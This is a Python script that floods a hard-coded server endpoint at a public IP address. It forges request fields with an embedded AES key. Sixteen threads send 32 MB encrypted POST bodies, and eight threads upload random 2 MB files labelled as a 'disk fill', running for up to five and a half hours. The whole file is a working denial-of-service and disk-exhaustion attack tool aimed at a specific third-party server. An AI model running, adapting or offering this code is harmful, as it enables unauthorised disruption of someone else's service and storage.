import os, time, base64, random, threading, urllib.parse, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE = "http://54.95.215.23/api.php"
KEY = b"DCM4ERIaivoPsTYw"

def E(v):
    return base64.b64encode(AES.new(KEY, AES.MODE_ECB).encrypt(pad(str(v).encode(), 16))).decode()

MAX = int(os.environ.get("MAX_SECONDS", "19800"))
END = time.time() + MAX

# 32 MB -> base64 encrypted form body, one copy shared by all threads
_big = E("A" * (32 * 1024 * 1024))
BODY = urllib.parse.urlencode({"data":_big,"bigtype":E("201"),"type":E("1"),"a":E("1"),"b":E("1"),"c":E("1")})
HEAD = {"Content-Type":"application/x-www-form-urlencoded"}

# 2 MB file for type-9 disk fill
FILE = os.urandom(2 * 1024 * 1024)
FIELDS = {"data":E("2026-12-23 00:30:00"),"bigtype":E("200"),"type":E("9"),"a":E("deadbeefdeadbeef")}

def pressure_worker(n):
    s=requests.Session(); i=0
    while time.time() < END:
        try:
            r=s.post(BASE, data=BODY, headers=HEAD, timeout=300)
            i+=1
        except Exception:
            pass
    print("pressure",n,"done",i,flush=True)

def disk_worker(n):
    s=requests.Session(); i=0
    while time.time() < END:
        try:
            fn=f"$ωdeadbeefdeadbeef~2026-12-23 00:30:00~{random.randint(1000000,9999999)}.jpg"
            s.post(BASE, data=FIELDS, files={"file":(fn,FILE,"image/jpeg")}, timeout=120)
            i+=1
        except Exception:
            pass
    print("disk",n,"done",i,flush=True)

if __name__ == "__main__":
    ts=[threading.Thread(target=pressure_worker,args=(i,),daemon=True) for i in range(16)]
    ts+=[threading.Thread(target=disk_worker,args=(i,),daemon=True) for i in range(8)]
    for t in ts: t.start()
    start=time.time()
    while time.time() < END:
        time.sleep(30)
        print("alive",int(time.time()-start),"s",flush=True)
    for t in ts: t.join(10)
    print("finished",flush=True)
